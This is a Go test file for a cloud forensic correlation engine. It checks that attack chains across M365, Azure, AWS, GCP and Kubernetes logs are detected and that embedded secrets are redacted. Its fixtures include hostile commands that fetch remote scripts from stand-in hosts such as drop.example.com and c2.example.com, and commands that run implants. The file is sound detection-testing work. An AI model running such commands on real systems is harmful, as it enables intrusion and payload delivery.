package correlate

import (
	"fmt"
	"reflect"
	"strings"
	"testing"
	"time"

	"tracefall/internal/hostid"
	"tracefall/internal/model"
)

func cloudTestBaseTime() time.Time {
	return time.Date(2026, 8, 20, 12, 0, 0, 0, time.UTC)
}

// ---------- Chain 1: m365_bec_to_azure_controlplane_chain ----------

func TestCloudM365BECToAzureChain_PositivesAndNegatives(t *testing.T) {
	base := cloudTestBaseTime()

	events := []model.Event{
		// Positive 1: M365 BEC hidden inbox rule -> Azure VM RunCommand (same UPN, +45m).
		{
			ID:            "m365-bec-1",
			CaseID:        "case-c12",
			EventType:     corrEventM365UAL,
			Timestamp:     base,
			User:          "finance@example.com",
			NetworkSource: "203.0.113.10",
			Extra: map[string]string{
				"operation":          "New-InboxRule",
				"user_id":            "finance@example.com",
				"client_ip":          "203.0.113.10",
				"inbox_rule_actions": "DeleteMessage=true; ForwardTo=drop@external.example",
				"result_status":      "Succeeded",
			},
		},
		{
			ID:            "az-runcmd-1",
			CaseID:        "case-c12",
			EventType:     corrEventAzureActivity,
			Timestamp:     base.Add(45 * time.Minute),
			User:          "finance@example.com",
			NetworkSource: "198.51.100.77",
			Extra: map[string]string{
				"operation_name":  "Microsoft.Compute/virtualMachines/runCommand/action",
				"caller":          "finance@example.com",
				"caller_ip":       "198.51.100.77",
				"resource_id":     "/subscriptions/sub-syn-001/resourceGroups/rg-prod/providers/Microsoft.Compute/virtualMachines/vm-fin-01",
				"subscription_id": "sub-syn-001",
				"result_type":     "Success",
			},
		},
		// Positive 2: Entra risky sign-in -> Azure diagnostic delete (same IP, -10m lead allowed).
		{
			ID:            "entra-risk-1",
			CaseID:        "case-c12",
			EventType:     corrEventAzureEntra,
			Timestamp:     base.Add(10 * time.Minute),
			User:          "admin@example.com",
			NetworkSource: "203.0.113.44",
			Extra: map[string]string{
				"category":   "SignInLogs",
				"upn":        "admin@example.com",
				"client_ip":  "203.0.113.44",
				"risk_level": "high",
			},
		},
		{
			ID:            "az-diagdel-1",
			CaseID:        "case-c12",
			EventType:     corrEventAzureActivity,
			Timestamp:     base, // -10m before entra-risk-1 (within [-15m, +6h])
			User:          "sp-deployer@example.com",
			NetworkSource: "203.0.113.44",
			Extra: map[string]string{
				"operation_name": "Microsoft.Insights/diagnosticSettings/delete",
				"caller":         "sp-deployer@example.com",
				"caller_ip":      "203.0.113.44",
				"resource_id":    "/subscriptions/sub-syn-001/providers/microsoft.insights/diagnosticSettings/audit-diag",
				"result_type":    "Success",
			},
		},
		// Negative 1: Out of window (+7h).
		{
			ID:            "az-late-1",
			CaseID:        "case-c12",
			EventType:     corrEventAzureActivity,
			Timestamp:     base.Add(7 * time.Hour),
			User:          "finance@example.com",
			NetworkSource: "203.0.113.10",
			Extra: map[string]string{
				"operation_name": "Microsoft.Storage/storageAccounts/listKeys/action",
				"caller":         "finance@example.com",
				"caller_ip":      "203.0.113.10",
				"result_type":    "Success",
			},
		},
		// Negative 2: Benign normal Entra sign-in (no anomaly) + Azure KeyVault.
		{
			ID:            "entra-normal-1",
			CaseID:        "case-c12",
			EventType:     corrEventAzureEntra,
			Timestamp:     base,
			User:          "normal@example.com",
			NetworkSource: "198.51.100.5",
			Extra: map[string]string{
				"category":   "SignInLogs",
				"upn":        "normal@example.com",
				"client_ip":  "198.51.100.5",
				"error_code": "0",
			},
		},
		{
			ID:            "az-kv-normal",
			CaseID:        "case-c12",
			EventType:     corrEventAzureActivity,
			Timestamp:     base.Add(5 * time.Minute),
			User:          "normal@example.com",
			NetworkSource: "198.51.100.5",
			Extra: map[string]string{
				"operation_name": "SecretGet",
				"caller":         "normal@example.com",
				"caller_ip":      "198.51.100.5",
				"result_type":    "Success",
			},
		},
		// Negative 3: Unrelated user & IP.
		{
			ID:            "az-other-1",
			CaseID:        "case-c12",
			EventType:     corrEventAzureActivity,
			Timestamp:     base.Add(15 * time.Minute),
			User:          "other@example.com",
			NetworkSource: "192.0.2.88",
			Extra: map[string]string{
				"operation_name": "Microsoft.Storage/storageAccounts/listKeys/action",
				"caller":         "other@example.com",
				"caller_ip":      "192.0.2.88",
				"result_type":    "Success",
			},
		},
	}

	corrs := BuildCloudCorrelationChains("case-c12", events, hostid.Build(events))
	got := findCorrsByType(corrs, corrM365BECToAzure)
	if len(got) != 2 {
		t.Fatalf("expected 2 %s chains, got %d: %+v", corrM365BECToAzure, len(got), got)
	}
	for _, c := range got {
		if containsID(c.EventIDs, "az-late-1") || containsID(c.EventIDs, "entra-normal-1") || containsID(c.EventIDs, "az-other-1") {
			t.Errorf("unexpected negative event included in %s: %v", c.Title, c.EventIDs)
		}
	}
}

// ---------- Chain 2: cloud_remote_exec_to_host_chain ----------

func TestCloudRemoteExecToHostChain_MultiCloudAndAntiFP(t *testing.T) {
	base := cloudTestBaseTime()

	events := []model.Event{
		// Positive 1: AWS SSM SendCommand -> EVTX PowerShell script via instance ID + secret redaction.
		{
			ID:            "aws-ssm-1",
			CaseID:        "case-c12",
			Host:          "123456789012",
			EventType:     corrEventAWSCloudTrail,
			Timestamp:     base,
			User:          "arn:aws:iam::123456789012:user/ops-admin",
			NetworkSource: "203.0.113.21",
			Extra: map[string]string{
				"account_id":    "123456789012",
				"event_name":    "SendCommand",
				"ssm_document":  "AWS-RunPowerShellScript",
				"ssm_instances": "i-0123456789abcdef0",
				"ssm_commands":  "powershell -c Invoke-WebRequest https://drop.example.com/stage_alpha99.ps1 --password SecretCloudPass999",
			},
		},
		{
			ID:          "evtx-ps-1",
			CaseID:      "case-c12",
			Host:        "ec2-win-01",
			EventType:   model.EventPowerShellScript,
			Timestamp:   base.Add(3 * time.Minute),
			User:        "SYSTEM",
			CommandLine: "Invoke-WebRequest https://drop.example.com/stage_alpha99.ps1",
			Extra:       map[string]string{"instance_id": "i-0123456789abcdef0"},
		},
		// Positive 2: Azure VM RunCommand -> Windows service install via VM name extracted from resource_id.
		{
			ID:            "az-run-2",
			CaseID:        "case-c12",
			Host:          "sub-syn-001",
			EventType:     corrEventAzureActivity,
			Timestamp:     base.Add(10 * time.Minute),
			User:          "attacker@example.com",
			NetworkSource: "203.0.113.22",
			Extra: map[string]string{
				"operation_name":  "Microsoft.Compute/virtualMachines/runCommand/action",
				"resource_id":     "/subscriptions/sub-syn-001/resourceGroups/rg-app/providers/Microsoft.Compute/virtualMachines/vm-azure-02",
				"subscription_id": "sub-syn-001",
				"result_type":     "Success",
			},
		},
		{
			ID:        "evtx-svc-2",
			CaseID:    "case-c12",
			Host:      "vm-azure-02",
			EventType: model.EventServiceInstall,
			Timestamp: base.Add(14 * time.Minute),
			Extra: map[string]string{
				"service_name": "UpdaterHelperSvc",
				"image_path":   `C:\ProgramData\beacon_svc.exe`,
			},
		},
		// Positive 3: GCP setMetadata startup-script -> linux_audit_tty on same GCP instance.
		{
			ID:            "gcp-meta-3",
			CaseID:        "case-c12",
			Host:          "proj-synthetic-001",
			EventType:     corrEventGCPAudit,
			Timestamp:     base.Add(20 * time.Minute),
			User:          "ops@example.com",
			NetworkSource: "203.0.113.23",
			Extra: map[string]string{
				"project_id":      "proj-synthetic-001",
				"method_name":     "v1.compute.instances.setMetadata",
				"resource_name":   "projects/proj-synthetic-001/zones/us-central1-a/instances/gce-app-03",
				"metadata_keys":   "startup-script",
				"request_summary": "startup-script=/usr/local/bin/deploy_implant_03.sh",
				"status_code":     "0",
			},
		},
		{
			ID:        "tty-3",
			CaseID:    "case-c12",
			Host:      "gce-app-03",
			EventType: corrEventLinuxAuditTTY,
			Timestamp: base.Add(25 * time.Minute),
			Extra: map[string]string{
				"tty_input": "chmod +x /usr/local/bin/deploy_implant_03.sh && /usr/local/bin/deploy_implant_03.sh",
			},
		},
		// Negative 1: Cross-host rejection (Azure vm-alpha vs endpoint vm-beta with shared command token).
		{
			ID:          "az-cross-1",
			CaseID:      "case-c12",
			Host:        "sub-syn-001",
			EventType:   corrEventAzureActivity,
			Timestamp:   base.Add(30 * time.Minute),
			User:        "ops@example.com",
			CommandLine: "curl https://c2.example.com/shared_payload_token.sh",
			Extra: map[string]string{
				"operation_name":  "Microsoft.Compute/virtualMachines/runCommand/action",
				"resource_id":     "/subscriptions/sub-syn-001/resourceGroups/rg-app/providers/Microsoft.Compute/virtualMachines/vm-alpha",
				"subscription_id": "sub-syn-001",
				"result_type":     "Success",
			},
		},
		{
			ID:          "proc-cross-beta",
			CaseID:      "case-c12",
			Host:        "vm-beta",
			EventType:   model.EventProcessCreate,
			Timestamp:   base.Add(32 * time.Minute),
			ProcessName: "curl",
			CommandLine: "curl https://c2.example.com/shared_payload_token.sh",
		},
		// Negative 2: Out-of-window (+3h after AWS SSM).
		{
			ID:          "evtx-ps-late",
			CaseID:      "case-c12",
			Host:        "ec2-win-01",
			EventType:   model.EventPowerShellScript,
			Timestamp:   base.Add(3 * time.Hour),
			CommandLine: "Invoke-WebRequest https://drop.example.com/stage_alpha99.ps1",
			Extra:       map[string]string{"instance_id": "i-0123456789abcdef0"},
		},
	}

	corrs := BuildCloudCorrelationChains("case-c12", events, hostid.Build(events))
	got := findCorrsByType(corrs, corrCloudRemoteExecToHost)
	if len(got) != 3 {
		t.Fatalf("expected 3 %s chains (AWS, Azure, GCP), got %d: %+v", corrCloudRemoteExecToHost, len(got), got)
	}
	for _, c := range got {
		if strings.Contains(c.Description, "SecretCloudPass999") {
			t.Errorf("secret leaked in cloud remote exec chain: %s", c.Description)
		}
		if containsID(c.EventIDs, "proc-cross-beta") || containsID(c.EventIDs, "evtx-ps-late") {
			t.Errorf("negative event leaked into chain %s: %v", c.Title, c.EventIDs)
		}
	}
}

// ---------- Chain 3: k8s_pod_exec_to_linux_implant_chain ----------

func TestCloudK8sExecToLinuxImplantChain_DatedUndatedAndCrossScope(t *testing.T) {
	base := cloudTestBaseTime()

	events := []model.Event{
		// Positive 1: K8s pods/exec -> Linux process create via pod name + distinctive command (redacted).
		{
			ID:            "k8s-exec-1",
			CaseID:        "case-c12",
			Host:          "eks-prod-cluster",
			EventType:     corrEventK8sAudit,
			Timestamp:     base,
			User:          "compromised@example.com",
			NetworkSource: "203.0.113.60",
			Extra: map[string]string{
				"verb":          "create",
				"resource":      "pods",
				"subresource":   "exec",
				"namespace":     "payments",
				"object_name":   "checkout-api-7f8b",
				"username":      "compromised@example.com",
				"response_code": "200",
				"exec_command":  "/tmp/k8s_loader_x64 --token BearerSuperSecretToken999",
			},
		},
		{
			ID:          "linux-proc-1",
			CaseID:      "case-c12",
			Host:        "worker-node-01",
			EventType:   model.EventProcessCreate,
			Timestamp:   base.Add(2 * time.Minute),
			ProcessName: "k8s_loader_x64",
			CommandLine: "/tmp/k8s_loader_x64 --daemon",
			Extra: map[string]string{
				"k8s_namespace":  "payments",
				"pod_name":       "checkout-api-7f8b",
				"container_name": "k8s_app_checkout-api-7f8b_payments_uid1",
			},
		},
		// Positive 2: Privileged hostPath pod -> undated memory_linux_ebpf snapshot on same node (zero-timestamp safe).
		{
			ID:            "k8s-priv-2",
			CaseID:        "case-c12",
			Host:          "eks-prod-cluster",
			EventType:     corrEventK8sAudit,
			Timestamp:     base.Add(15 * time.Minute),
			User:          "attacker@example.com",
			NetworkSource: "203.0.113.61",
			Extra: map[string]string{
				"verb":           "create",
				"resource":       "pods",
				"namespace":      "staging",
				"object_name":    "node-escape-pod",
				"node_name":      "worker-node-02",
				"pod_privileged": "true",
				"host_paths":     "/var/run/docker.sock",
				"response_code":  "201",
			},
		},
		{
			ID:        "mem-ebpf-2",
			CaseID:    "case-c12",
			Host:      "worker-node-02",
			EventType: corrEventMemoryLinuxEBPF,
			// Undated memory snapshot
			Extra: map[string]string{
				"prog_name": "hide_pid_xdp",
			},
		},
		// Negative 1: Different namespace contradiction.
		{
			ID:          "linux-proc-wrongns",
			CaseID:      "case-c12",
			Host:        "worker-node-01",
			EventType:   model.EventProcessCreate,
			Timestamp:   base.Add(3 * time.Minute),
			ProcessName: "k8s_loader_x64",
			CommandLine: "/tmp/k8s_loader_x64 --daemon",
			Extra: map[string]string{
				"k8s_namespace": "other-ns",
				"pod_name":      "other-pod",
			},
		},
		// Negative 2: Out of window (+3h).
		{
			ID:          "linux-proc-late",
			CaseID:      "case-c12",
			Host:        "worker-node-01",
			EventType:   model.EventProcessCreate,
			Timestamp:   base.Add(3 * time.Hour),
			ProcessName: "k8s_loader_x64",
			Extra: map[string]string{
				"k8s_namespace": "payments",
				"pod_name":      "checkout-api-7f8b",
			},
		},
	}

	corrs := BuildCloudCorrelationChains("case-c12", events, hostid.Build(events))
	got := findCorrsByType(corrs, corrK8sExecToLinuxImplant)
	if len(got) != 2 {
		t.Fatalf("expected 2 %s chains, got %d: %+v", corrK8sExecToLinuxImplant, len(got), got)
	}
	for _, c := range got {
		if strings.Contains(c.Title+" "+c.Description, "0001") {
			t.Errorf("zero timestamp year 0001 leaked: %s", c.Description)
		}
		if strings.Contains(c.Description, "BearerSuperSecretToken999") {
			t.Errorf("k8s exec secret leaked: %s", c.Description)
		}
		if containsID(c.EventIDs, "linux-proc-wrongns") || containsID(c.EventIDs, "linux-proc-late") {
			t.Errorf("negative event leaked into %s: %v", c.Title, c.EventIDs)
		}
	}
}

// ---------- Chain 4: cloud_key_persistence_to_exfil_chain ----------

func TestCloudKeyPersistToExfilChain_PositivesAndWindowBounds(t *testing.T) {
	base := cloudTestBaseTime()

	events := []model.Event{
		// Positive 1: AWS CreateAccessKey for svc-backup -> GetSecretValue by newly provisioned svc-backup (+4h).
		{
			ID:            "aws-key-1",
			CaseID:        "case-c12",
			Host:          "123456789012",
			EventType:     corrEventAWSCloudTrail,
			Timestamp:     base,
			User:          "arn:aws:iam::123456789012:user/compromised-admin",
			NetworkSource: "203.0.113.10",
			Extra: map[string]string{
				"account_id":     "123456789012",
				"event_name":     "CreateAccessKey",
				"user_arn":       "arn:aws:iam::123456789012:user/compromised-admin",
				"request_params": `{"userName":"svc-backup"}`,
			},
		},
		{
			ID:            "aws-sec-1",
			CaseID:        "case-c12",
			Host:          "123456789012",
			EventType:     corrEventAWSCloudTrail,
			Timestamp:     base.Add(4 * time.Hour),
			User:          "arn:aws:iam::123456789012:user/svc-backup",
			NetworkSource: "198.51.100.99",
			Extra: map[string]string{
				"account_id": "123456789012",
				"event_name": "GetSecretValue",
				"user_arn":   "arn:aws:iam::123456789012:user/svc-backup",
			},
		},
		// Positive 2: GCP CreateServiceAccountKey -> GCP AccessSecretVersion + GWS Drive download by same principal/IP (+2h).
		{
			ID:            "gcp-sakey-2",
			CaseID:        "case-c12",
			Host:          "proj-synthetic-001",
			EventType:     corrEventGCPAudit,
			Timestamp:     base.Add(1 * time.Hour),
			User:          "alice@example.com",
			NetworkSource: "203.0.113.55",
			Extra: map[string]string{
				"project_id":      "proj-synthetic-001",
				"method_name":     "google.iam.admin.v1.CreateServiceAccountKey",
				"principal_email": "alice@example.com",
				"resource_name":   "projects/proj-synthetic-001/serviceAccounts/sa-data@proj-synthetic-001.iam.gserviceaccount.com",
				"caller_ip":       "203.0.113.55",
				"status_code":     "0",
			},
		},
		{
			ID:            "gcp-sec-2",
			CaseID:        "case-c12",
			Host:          "proj-synthetic-001",
			EventType:     corrEventGCPAudit,
			Timestamp:     base.Add(3 * time.Hour),
			User:          "sa-data@proj-synthetic-001.iam.gserviceaccount.com",
			NetworkSource: "198.51.100.120",
			Extra: map[string]string{
				"project_id":      "proj-synthetic-001",
				"method_name":     "google.cloud.secretmanager.v1.SecretManagerService.AccessSecretVersion",
				"principal_email": "sa-data@proj-synthetic-001.iam.gserviceaccount.com",
				"caller_ip":       "198.51.100.120",
				"status_code":     "0",
			},
		},
		{
			ID:            "gws-dl-2",
			CaseID:        "case-c12",
			Host:          "C01234567",
			EventType:     corrEventGWorkspaceAudit,
			Timestamp:     base.Add(3*time.Hour + 15*time.Minute),
			User:          "alice@example.com",
			NetworkSource: "203.0.113.55",
			Extra: map[string]string{
				"application_name": "drive",
				"event_name":       "download",
				"actor_email":      "alice@example.com",
				"caller_ip":        "203.0.113.55",
				"doc_id":           "doc-syn-001",
			},
		},
		// Negative 1: Exfil BEFORE key creation (-5m, outside [0, +24h]).
		{
			ID:            "aws-sec-before",
			CaseID:        "case-c12",
			Host:          "123456789012",
			EventType:     corrEventAWSCloudTrail,
			Timestamp:     base.Add(-5 * time.Minute),
			User:          "arn:aws:iam::123456789012:user/svc-backup",
			NetworkSource: "203.0.113.10",
			Extra: map[string]string{
				"account_id": "123456789012",
				"event_name": "GetSecretValue",
				"user_arn":   "arn:aws:iam::123456789012:user/svc-backup",
			},
		},
		// Negative 2: Exfil >24h after key creation (+25h).
		{
			ID:            "aws-sec-late",
			CaseID:        "case-c12",
			Host:          "123456789012",
			EventType:     corrEventAWSCloudTrail,
			Timestamp:     base.Add(25 * time.Hour),
			User:          "arn:aws:iam::123456789012:user/svc-backup",
			NetworkSource: "203.0.113.10",
			Extra: map[string]string{
				"account_id": "123456789012",
				"event_name": "GetSecretValue",
				"user_arn":   "arn:aws:iam::123456789012:user/svc-backup",
			},
		},
		// Negative 3: Different actor & IP in same AWS account (must NOT false-positive).
		{
			ID:            "aws-sec-other",
			CaseID:        "case-c12",
			Host:          "123456789012",
			EventType:     corrEventAWSCloudTrail,
			Timestamp:     base.Add(1 * time.Hour),
			User:          "arn:aws:iam::123456789012:user/unrelated-bob",
			NetworkSource: "192.0.2.200",
			Extra: map[string]string{
				"account_id": "123456789012",
				"event_name": "GetObject",
				"user_arn":   "arn:aws:iam::123456789012:user/unrelated-bob",
			},
		},
	}

	corrs := BuildCloudCorrelationChains("case-c12", events, hostid.Build(events))
	got := findCorrsByType(corrs, corrCloudKeyPersistToExfil)
	if len(got) < 2 {
		t.Fatalf("expected >= 2 %s chains, got %d: %+v", corrCloudKeyPersistToExfil, len(got), got)
	}
	for _, c := range got {
		if containsID(c.EventIDs, "aws-sec-before") || containsID(c.EventIDs, "aws-sec-late") || containsID(c.EventIDs, "aws-sec-other") {
			t.Errorf("negative event leaked into %s: %v", c.Title, c.EventIDs)
		}
	}
}

// ---------- Caps, End-to-End correlate.Run, and Determinism ----------

func TestCloudCorrelationChains_CapsAndRunDeterminism(t *testing.T) {
	base := cloudTestBaseTime()

	// Build 60 distinct M365->Azure pairs to verify 50-chain cap, and 35 Azure events on one actor to verify 25-EventID cap.
	var capEvents []model.Event
	for i := 0; i < 60; i++ {
		upn := fmt.Sprintf("user-%03d@example.com", i)
		ip := fmt.Sprintf("203.0.113.%d", (i%200)+1)
		capEvents = append(capEvents,
			model.Event{
				ID:        fmt.Sprintf("cap-m365-%03d", i),
				CaseID:    "case-cap",
				EventType: corrEventM365UAL,
				Timestamp: base.Add(time.Duration(i) * time.Second),
				User:      upn,
				Extra: map[string]string{
					"operation":          "New-InboxRule",
					"user_id":            upn,
					"client_ip":          ip,
					"inbox_rule_actions": "DeleteMessage=true",
				},
			},
			model.Event{
				ID:        fmt.Sprintf("cap-az-%03d", i),
				CaseID:    "case-cap",
				EventType: corrEventAzureActivity,
				Timestamp: base.Add(time.Duration(i)*time.Second + time.Minute),
				User:      upn,
				Extra: map[string]string{
					"operation_name": "Microsoft.Storage/storageAccounts/listKeys/action",
					"caller":         upn,
					"caller_ip":      ip,
					"result_type":    "Success",
				},
			},
		)
	}
	for j := 0; j < 35; j++ {
		capEvents = append(capEvents, model.Event{
			ID:        fmt.Sprintf("cap-az-burst-%03d", j),
			CaseID:    "case-cap",
			EventType: corrEventAzureActivity,
			Timestamp: base.Add(time.Duration(j+2) * time.Minute),
			User:      "user-000@example.com",
			Extra: map[string]string{
				"operation_name": "SecretGet",
				"caller":         "user-000@example.com",
				"caller_ip":      "203.0.113.1",
				"result_type":    "Success",
			},
		})
	}

	capGot := findCorrsByType(BuildCloudCorrelationChains("case-cap", capEvents, nil), corrM365BECToAzure)
	if len(capGot) != maxCloudChainsPerType {
		t.Fatalf("expected exactly %d capped chains, got %d", maxCloudChainsPerType, len(capGot))
	}
	for _, c := range capGot {
		if len(c.EventIDs) > maxCloudChainEventIDs {
			t.Errorf("chain %s exceeded max EventIDs (%d > %d)", c.Title, len(c.EventIDs), maxCloudChainEventIDs)
		}
	}

	// End-to-end correlate.Run with all 4 chain types + reversed slice determinism.
	e2e := []model.Event{
		// Chain 1
		{
			ID: "e2e-m365", CaseID: "case-e2e", EventType: corrEventM365UAL, Timestamp: base, User: "exec@example.com",
			Extra: map[string]string{"operation": "New-InboxRule", "user_id": "exec@example.com", "client_ip": "203.0.113.11", "inbox_rule_actions": "ForwardTo=ext@external.example"},
		},
		{
			ID: "e2e-az", CaseID: "case-e2e", EventType: corrEventAzureActivity, Timestamp: base.Add(20 * time.Minute), User: "exec@example.com",
			Extra: map[string]string{"operation_name": "Microsoft.Storage/storageAccounts/listKeys/action", "caller": "exec@example.com", "caller_ip": "203.0.113.11", "result_type": "Success"},
		},
		// Chain 2
		{
			ID: "e2e-ssm", CaseID: "case-e2e", Host: "123456789012", EventType: corrEventAWSCloudTrail, Timestamp: base, User: "ops@example.com",
			Extra: map[string]string{"account_id": "123456789012", "event_name": "SendCommand", "ssm_document": "AWS-RunShellScript", "ssm_instances": "i-0abc1234def567890", "ssm_commands": "/tmp/run_implant_e2e.sh"},
		},
		{
			ID: "e2e-ps", CaseID: "case-e2e", Host: "ec2-host-01", EventType: model.EventPowerShellScript, Timestamp: base.Add(3 * time.Minute), CommandLine: "/tmp/run_implant_e2e.sh",
			Extra: map[string]string{"instance_id": "i-0abc1234def567890"},
		},
		// Chain 3
		{
			ID: "e2e-k8s", CaseID: "case-e2e", Host: "eks-cluster-01", EventType: corrEventK8sAudit, Timestamp: base, User: "ops@example.com",
			Extra: map[string]string{"verb": "create", "resource": "pods", "subresource": "exec", "namespace": "prod", "object_name": "web-pod-01", "username": "ops@example.com", "response_code": "200", "exec_command": "/tmp/beacon_k8s"},
		},
		{
			ID: "e2e-docker", CaseID: "case-e2e", Host: "node-01", EventType: corrEventDockerContainer, Timestamp: base.Add(4 * time.Minute),
			Extra: map[string]string{"k8s_namespace": "prod", "pod_name": "web-pod-01", "container_name": "k8s_web_web-pod-01_prod"},
		},
		// Chain 4
		{
			ID: "e2e-entra-cred", CaseID: "case-e2e", EventType: corrEventAzureEntra, Timestamp: base, User: "app-admin@example.com",
			Extra: map[string]string{"category": "AuditLogs", "operation_name": "Add service principal credentials", "upn": "app-admin@example.com", "client_ip": "198.51.100.88", "credential_added": "true"},
		},
		{
			ID: "e2e-m365-dl", CaseID: "case-e2e", EventType: corrEventM365UAL, Timestamp: base.Add(2 * time.Hour), User: "app-admin@example.com",
			Extra: map[string]string{"operation": "FileDownloaded", "user_id": "app-admin@example.com", "client_ip": "198.51.100.88", "source_file_name": "finance-q4.xlsx"},
		},
	}

	reversed := make([]model.Event, len(e2e))
	for i := range e2e {
		reversed[len(e2e)-1-i] = e2e[i]
	}

	run1 := Run("case-e2e", e2e)
	run2 := Run("case-e2e", reversed)

	for _, wantType := range []string{
		corrM365BECToAzure,
		corrCloudRemoteExecToHost,
		corrK8sExecToLinuxImplant,
		corrCloudKeyPersistToExfil,
	} {
		g1 := findCorrsByType(run1, wantType)
		g2 := findCorrsByType(run2, wantType)
		if len(g1) != 1 {
			t.Errorf("correlate.Run expected 1 %s chain, got %d", wantType, len(g1))
		}
		if !reflect.DeepEqual(g1, g2) {
			t.Errorf("correlate.Run not deterministic for %s:\nrun1=%+v\nrun2=%+v", wantType, g1, g2)
		}
	}
}
